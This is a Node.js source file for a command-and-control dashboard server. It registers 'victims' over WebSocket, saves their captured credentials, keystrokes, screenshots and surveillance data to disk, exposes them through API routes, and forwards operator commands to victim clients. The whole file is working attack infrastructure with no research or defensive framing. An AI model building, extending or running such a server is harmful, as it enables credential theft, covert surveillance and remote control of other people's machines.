const express = require('express');
const WebSocket = require('ws');
const http = require('http');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');

class DashboardServer {
    constructor(port = 3000) {
        this.port = port;
        this.app = express();
        this.server = http.createServer(this.app);
        this.wss = new WebSocket.Server({ server: this.server });
        this.clients = new Map();
        this.victims = new Map();
        this.dataDir = path.join(__dirname, '..', 'data');
        this.logsDir = path.join(__dirname, '..', 'logs');
        
        this.setupDirectories();
        this.setupExpress();
        this.setupWebSocket();
        this.setupDataSync();
    }

    setupDirectories() {
        // Create required directories
        [
            this.dataDir,
            path.join(this.dataDir, 'credentials'),
            path.join(this.dataDir, 'sessions'),
            path.join(this.dataDir, 'surveillance'),
            path.join(this.dataDir, 'keystrokes'),
            path.join(this.dataDir, 'screenshots'),
            this.logsDir
        ].forEach(dir => {
            if (!fs.existsSync(dir)) {
                fs.mkdirSync(dir, { recursive: true });
            }
        });
    }

    setupExpress() {
        this.app.use(express.json());
        this.app.use(express.static(path.join(__dirname, 'public')));
        
        // API Routes
        this.app.get('/api/victims', (req, res) => {
            const victims = Array.from(this.victims.values());
            res.json(victims);
        });

        this.app.get('/api/credentials', (req, res) => {
            const credentialsPath = path.join(this.dataDir, 'credentials');
            const files = fs.readdirSync(credentialsPath);
            const credentials = files.map(file => {
                return JSON.parse(fs.readFileSync(path.join(credentialsPath, file)));
            });
            res.json(credentials);
        });

        this.app.get('/api/surveillance/:victimId', (req, res) => {
            const { victimId } = req.params;
            const victimPath = path.join(this.dataDir, 'surveillance', victimId);
            if (!fs.existsSync(victimPath)) {
                return res.json([]);
            }
            const files = fs.readdirSync(victimPath);
            res.json(files);
        });

        // Health check endpoint
        this.app.get('/health', (req, res) => {
            res.json({ status: 'ok', timestamp: new Date().toISOString() });
        });
    }

    setupWebSocket() {
        this.wss.on('connection', (ws, req) => {
            const clientId = crypto.randomBytes(16).toString('hex');
            
            // Store client info
            this.clients.set(clientId, {
                ws,
                type: req.headers['x-client-type'] || 'unknown',
                connectedAt: new Date(),
                lastActivity: new Date()
            });

            // Handle client messages
            ws.on('message', (message) => {
                try {
                    const data = JSON.parse(message);
                    this.handleClientMessage(clientId, data);
                } catch (error) {
                    console.error('Error handling message:', error);
                }
            });

            // Handle client disconnect
            ws.on('close', () => {
                this.handleClientDisconnect(clientId);
            });

            // Send initial connection confirmation
            ws.send(JSON.stringify({
                type: 'connection_established',
                clientId,
                timestamp: new Date().toISOString()
            }));
        });
    }

    setupDataSync() {
        // Sync data from files every 30 seconds
        setInterval(() => {
            this.syncDataFromFiles();
        }, 30000);

        // Clean up inactive clients every minute
        setInterval(() => {
            this.cleanupInactiveClients();
        }, 60000);
    }

    handleClientMessage(clientId, message) {
        const client = this.clients.get(clientId);
        if (!client) return;

        client.lastActivity = new Date();

        switch (message.type) {
            case 'victim_connected':
                this.handleVictimConnection(message.data);
                break;
            case 'credentials_captured':
                this.handleCredentialCapture(message.data);
                break;
            case 'surveillance_data':
                this.handleSurveillanceData(message.data);
                break;
            case 'command':
                this.handleCommand(message.data);
                break;
            default:
                console.log('Unknown message type:', message.type);
        }
    }

    handleVictimConnection(data) {
        const victimId = data.victimId;
        this.victims.set(victimId, {
            ...data,
            connectedAt: new Date().toISOString(),
            lastActivity: new Date().toISOString()
        });

        // Notify all dashboard clients
        this.broadcastToDashboards({
            type: 'victim_connected',
            data: this.victims.get(victimId)
        });
    }

    handleCredentialCapture(data) {
        const { victimId, credentials } = data;
        const filename = `${victimId}_${Date.now()}.json`;
        const filePath = path.join(this.dataDir, 'credentials', filename);

        fs.writeFileSync(filePath, JSON.stringify({
            ...credentials,
            victimId,
            timestamp: new Date().toISOString()
        }, null, 2));

        // Notify all dashboard clients
        this.broadcastToDashboards({
            type: 'credentials_captured',
            data: { victimId, credentials }
        });
    }

    handleSurveillanceData(data) {
        const { victimId, type, content } = data;
        const victimDir = path.join(this.dataDir, 'surveillance', victimId);
        
        if (!fs.existsSync(victimDir)) {
            fs.mkdirSync(victimDir, { recursive: true });
        }

        const filename = `${type}_${Date.now()}.json`;
        const filePath = path.join(victimDir, filename);

        fs.writeFileSync(filePath, JSON.stringify({
            type,
            content,
            timestamp: new Date().toISOString()
        }, null, 2));

        // Notify all dashboard clients
        this.broadcastToDashboards({
            type: 'surveillance_data',
            data: { victimId, type, filename }
        });
    }

    handleCommand(data) {
        const { victimId, command } = data;
        const victim = this.victims.get(victimId);
        if (!victim) return;

        // Log command
        const logPath = path.join(this.logsDir, `commands_${victimId}.log`);
        fs.appendFileSync(logPath, `${new Date().toISOString()} - ${command}\n`);

        // Send command to victim's WebSocket if connected
        this.broadcastToVictim(victimId, {
            type: 'command',
            data: command
        });
    }

    handleClientDisconnect(clientId) {
        const client = this.clients.get(clientId);
        if (!client) return;

        this.clients.delete(clientId);

        // If it was a victim, update victims list
        if (client.type === 'victim') {
            this.victims.delete(clientId);
            this.broadcastToDashboards({
                type: 'victim_disconnected',
                data: { victimId: clientId }
            });
        }
    }

    broadcastToDashboards(message) {
        this.clients.forEach((client, id) => {
            if (client.type === 'dashboard' && client.ws.readyState === WebSocket.OPEN) {
                client.ws.send(JSON.stringify(message));
            }
        });
    }

    broadcastToVictim(victimId, message) {
        this.clients.forEach((client, id) => {
            if (client.type === 'victim' && id === victimId && client.ws.readyState === WebSocket.OPEN) {
                client.ws.send(JSON.stringify(message));
            }
        });
    }

    syncDataFromFiles() {
        try {
            // Sync credentials
            const credentialsPath = path.join(this.dataDir, 'credentials');
            if (fs.existsSync(credentialsPath)) {
                const files = fs.readdirSync(credentialsPath);
                files.forEach(file => {
                    // Process each credential file
                });
            }

            // Sync surveillance data
            const surveillancePath = path.join(this.dataDir, 'surveillance');
            if (fs.existsSync(surveillancePath)) {
                const victimDirs = fs.readdirSync(surveillancePath);
                victimDirs.forEach(victimId => {
                    // Process each victim's surveillance data
                });
            }
        } catch (error) {
            console.error('Error syncing data from files:', error);
        }
    }

    cleanupInactiveClients() {
        const now = new Date();
        this.clients.forEach((client, id) => {
            const inactiveTime = now - client.lastActivity;
            if (inactiveTime > 5 * 60 * 1000) { // 5 minutes
                this.handleClientDisconnect(id);
            }
        });
    }

    start() {
        this.server.listen(this.port, () => {
            console.log(`🚀 Dashboard server running on port ${this.port}`);
            console.log(`💻 Dashboard available at http://localhost:${this.port}`);
            console.log(`📊 WebSocket server active`);
            console.log(`📁 Data directory: ${this.dataDir}`);
            console.log(`📝 Logs directory: ${this.logsDir}`);
        });
    }
}

// Start the dashboard server
const dashboardServer = new DashboardServer(process.env.DASHBOARD_PORT || 3000);
dashboardServer.start();